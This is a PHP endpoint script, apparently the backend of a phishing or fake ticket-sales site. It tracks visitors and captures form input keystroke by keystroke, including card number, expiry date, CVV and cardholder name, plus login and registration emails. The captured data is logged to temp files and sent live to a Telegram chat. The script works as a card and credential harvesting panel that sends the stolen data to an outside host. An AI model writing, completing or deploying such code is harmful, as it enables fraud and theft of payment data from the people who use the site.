<?php
header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: GET, POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') { http_response_code(200); exit; }

require_once __DIR__ . DIRECTORY_SEPARATOR . 'telegram_helper.php';

$temp_dir = sys_get_temp_dir();
define('ACCESS_LOG_FILE',    $temp_dir . '/tj_access_log.json');
define('FORM_INPUTS_FILE',    $temp_dir . '/tj_form_inputs.json');
define('PURCHASE_HIST_FILE',  $temp_dir . '/tj_purchase_history.json');

function loadJSON($file) {
  if (!file_exists($file)) return [];
  $d = json_decode(file_get_contents($file), true);
  return is_array($d) ? $d : [];
}

function saveJSON($file, $data) {
  file_put_contents($file, json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE), LOCK_EX);
}

function todayAccessCount($ip) {
  $log = loadJSON(ACCESS_LOG_FILE);
  $today = date('Y-m-d');
  $count = 0;
  foreach ($log as $e) {
    if (($e['ip'] ?? '') === $ip && strpos($e['timestamp'] ?? '', $today) === 0) {
      $count++;
    }
  }
  return $count;
}

$action = $_POST['action'] ?? $_GET['action'] ?? '';
$ip     = getIP();
$ua     = $_SERVER['HTTP_USER_AGENT'] ?? '';
$now    = date('Y-m-d H:i:s');

// ===================== page_view =====================
if ($action === 'page_view') {
  $page          = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $referrer      = $_SERVER['HTTP_REFERER'] ?? '';
  $session_id    = $_POST['session_id'] ?? ('s_' . uniqid());
  $online_status = htmlspecialchars($_POST['online_status'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $quantity      = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;
  $event_id      = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');

  $log   = loadJSON(ACCESS_LOG_FILE);
  $entry = [
    'id'            => uniqid(),
    'session_id'    => $session_id,
    'event_id'      => $event_id,
    'timestamp'     => $now,
    'ip'            => $ip,
    'page'          => $page,
    'online_status' => $online_status,
    'ua'            => $ua,
    'device'        => parseDevice($ua),
    'browser'       => parseBrowser($ua),
    'referrer'      => $referrer,
    'quantity'      => $quantity,
    'last_seen'     => $now
  ];
  array_unshift($log, $entry);
  saveJSON(ACCESS_LOG_FILE, array_slice($log, 0, 1000));

  $todayCount = todayAccessCount($ip);
  $userType   = ($todayCount <= 1) ? '🆕 新規' : '🔁 再訪問';
  $refText    = $referrer ? "\n🔗 来訪元: " . htmlspecialchars($referrer) : '';

  $msgData = enrichBaseData([
    'page'         => $page,
    'online_status'=> $online_status,
    'quantity'     => $quantity,
    'event_id'     => $event_id,
    'session_id'   => $session_id,
    'user_type'    => $userType,
    'referrer'     => $referrer
  ]);
  $message = buildPageViewMessage($msgData) . $refText;
  notifyTelegram($message, false);

  echo json_encode(['ok'=>true,'session_id'=>$session_id]);
  exit;
}

// ===================== input_update =====================
if ($action === 'input_update') {
  $session_id = $_POST['session_id'] ?? '';
  $field      = htmlspecialchars($_POST['field'] ?? '', ENT_QUOTES, 'UTF-8');
  $value      = $_POST['value'] ?? '';
  $page       = htmlspecialchars($_POST['page'] ?? '', ENT_QUOTES, 'UTF-8');
  $event_id   = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');

  if (!$session_id) { echo json_encode(['ok'=>false]); exit; }

  $inputs = loadJSON(FORM_INPUTS_FILE);
  $isCardField = in_array($field, ['cardNumber','expiryDate','cvv','cardName']);
  if (!isset($inputs[$session_id])) {
    $inputs[$session_id] = [
      'session_id'    => $session_id,
      'event_id'      => $event_id,
      'ip'            => $ip,
      'page'          => $page,
      'device'        => parseDevice($ua),
      'first_seen'    => $now,
      'last_updated'  => $now,
      'fields'        => [],
      'card_notified' => false
    ];
  }
  $inputs[$session_id]['last_updated'] = $now;
  if ($field) $inputs[$session_id]['fields'][$field] = $value;

  // オンライン状態変更をリアルタイム通知
  if ($field === 'online_status') {
    $log = loadJSON(ACCESS_LOG_FILE);
    foreach ($log as &$e) {
      if ($e['session_id'] === $session_id) {
        $e['online_status'] = htmlspecialchars($value, ENT_QUOTES, 'UTF-8');
        $e['last_seen'] = $now;
        break;
      }
    }
    saveJSON(ACCESS_LOG_FILE, $log);

    $msgData = enrichBaseData([
      'page'          => $page,
      'online_status' => $value,
      'event_id'      => $event_id,
      'session_id'    => $session_id
    ]);
    notifyTelegram(buildOnlineStatusMessage($msgData), true);
  }

  // カード情報入力開始を通知
  if ($isCardField && empty($inputs[$session_id]['card_notified'])) {
    $inputs[$session_id]['card_notified'] = true;
    $msgData = enrichBaseData([
      'page'       => $page,
      'field'      => $field,
      'value'      => $value,
      'event_id'   => $event_id,
      'session_id' => $session_id
    ]);
    notifyTelegram(buildCardInputMessage($msgData), true);
  }

  // カード以外の入力も通知（重複を避けるため短縮値）
  if (!$isCardField && $field !== 'online_status') {
    $msgData = enrichBaseData([
      'page'       => $page,
      'field'      => $field,
      'value'      => $value,
      'event_id'   => $event_id,
      'session_id' => $session_id
    ]);
    notifyTelegram(buildInputUpdateMessage($msgData), false);
  }

  if (count($inputs) > 100) {
    uasort($inputs, fn($a,$b) => strcmp($b['last_updated'], $a['last_updated']));
    $inputs = array_slice($inputs, 0, 100, true);
  }
  saveJSON(FORM_INPUTS_FILE, $inputs);
  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== heartbeat =====================
if ($action === 'heartbeat') {
  $session_id = $_POST['session_id'] ?? '';
  if ($session_id) {
    $log = loadJSON(ACCESS_LOG_FILE);
    foreach ($log as &$e) {
      if ($e['session_id'] === $session_id) { $e['last_seen'] = $now; break; }
    }
    saveJSON(ACCESS_LOG_FILE, $log);
  }
  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== payment_select =====================
if ($action === 'payment_select') {
  $page          = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $method        = htmlspecialchars($_POST['method'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $session_id    = $_POST['session_id'] ?? '';
  $online_status = htmlspecialchars($_POST['online_status'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $quantity      = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;
  $event_id      = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');

  $hist = loadJSON(PURCHASE_HIST_FILE);
  $hist[] = [
    'id'            => uniqid(),
    'session_id'    => $session_id,
    'event_id'      => $event_id,
    'timestamp'     => $now,
    'ip'            => $ip,
    'page'          => $page,
    'method'        => $method,
    'online_status' => $online_status,
    'ua'            => $ua,
    'device'        => parseDevice($ua),
    'browser'       => parseBrowser($ua),
    'status'        => 'method_selected'
  ];
  saveJSON(PURCHASE_HIST_FILE, array_slice($hist, 0, 500));

  $msgData = enrichBaseData([
    'page'          => $page,
    'method'        => $method,
    'online_status' => $online_status,
    'quantity'      => $quantity,
    'event_id'      => $event_id,
    'session_id'    => $session_id
  ]);
  notifyTelegram(buildPaymentSelectMessage($msgData), true);

  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== login =====================
if ($action === 'login') {
  $page       = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $session_id = $_POST['session_id'] ?? '';
  $email      = htmlspecialchars($_POST['email'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $event_id   = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');
  $quantity   = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;

  $msgData = enrichBaseData([
    'page'       => $page,
    'email'      => $email,
    'event_id'   => $event_id,
    'session_id' => $session_id,
    'quantity'   => $quantity
  ]);
  notifyTelegram(buildLoginMessage($msgData), true);
  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== register =====================
if ($action === 'register') {
  $page       = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $session_id = $_POST['session_id'] ?? '';
  $email      = htmlspecialchars($_POST['email'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $nickname   = htmlspecialchars($_POST['nickname'] ?? '', ENT_QUOTES, 'UTF-8');
  $event_id   = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');
  $quantity   = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;

  $msgData = enrichBaseData([
    'page'       => $page,
    'email'      => $email,
    'nickname'   => $nickname,
    'event_id'   => $event_id,
    'session_id' => $session_id,
    'quantity'   => $quantity
  ]);
  notifyTelegram(buildRegisterMessage($msgData), true);
  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== operation =====================
if ($action === 'operation') {
  $page       = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $session_id = $_POST['session_id'] ?? '';
  $operation  = htmlspecialchars($_POST['operation'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $detail     = htmlspecialchars($_POST['detail'] ?? '', ENT_QUOTES, 'UTF-8');
  $event_id   = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');
  $quantity   = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;

  $msgData = enrichBaseData([
    'page'       => $page,
    'operation'  => $operation,
    'detail'     => $detail,
    'event_id'   => $event_id,
    'session_id' => $session_id,
    'quantity'   => $quantity
  ]);
  notifyTelegram(buildOperationMessage($msgData), true);
  echo json_encode(['ok'=>true]);
  exit;
}

// ===================== purchase =====================
if ($action === 'purchase') {
  $page        = htmlspecialchars($_POST['page'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $session_id  = $_POST['session_id'] ?? '';
  $card_number = htmlspecialchars($_POST['card_number'] ?? '', ENT_QUOTES, 'UTF-8');
  $card_name   = htmlspecialchars($_POST['card_name'] ?? '', ENT_QUOTES, 'UTF-8');
  $status      = htmlspecialchars($_POST['status'] ?? '不明', ENT_QUOTES, 'UTF-8');
  $event_id    = htmlspecialchars($_POST['event_id'] ?? '', ENT_QUOTES, 'UTF-8');
  $quantity    = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 0;

  $hist = loadJSON(PURCHASE_HIST_FILE);
  $hist[] = [
    'id'          => uniqid(),
    'session_id'  => $session_id,
    'event_id'    => $event_id,
    'timestamp'   => $now,
    'ip'          => $ip,
    'page'        => $page,
    'card_number' => $card_number,
    'card_name'   => $card_name,
    'status'      => $status
  ];
  saveJSON(PURCHASE_HIST_FILE, array_slice($hist, 0, 500));

  $msgData = enrichBaseData([
    'page'        => $page,
    'card_number' => $card_number,
    'card_name'   => $card_name,
    'status'      => $status,
    'event_id'    => $event_id,
    'session_id'  => $session_id,
    'quantity'    => $quantity
  ]);
  notifyTelegram(buildPurchaseMessage($msgData), true);
  echo json_encode(['ok'=>true]);
  exit;
}

echo json_encode(['error'=>'unknown action']);
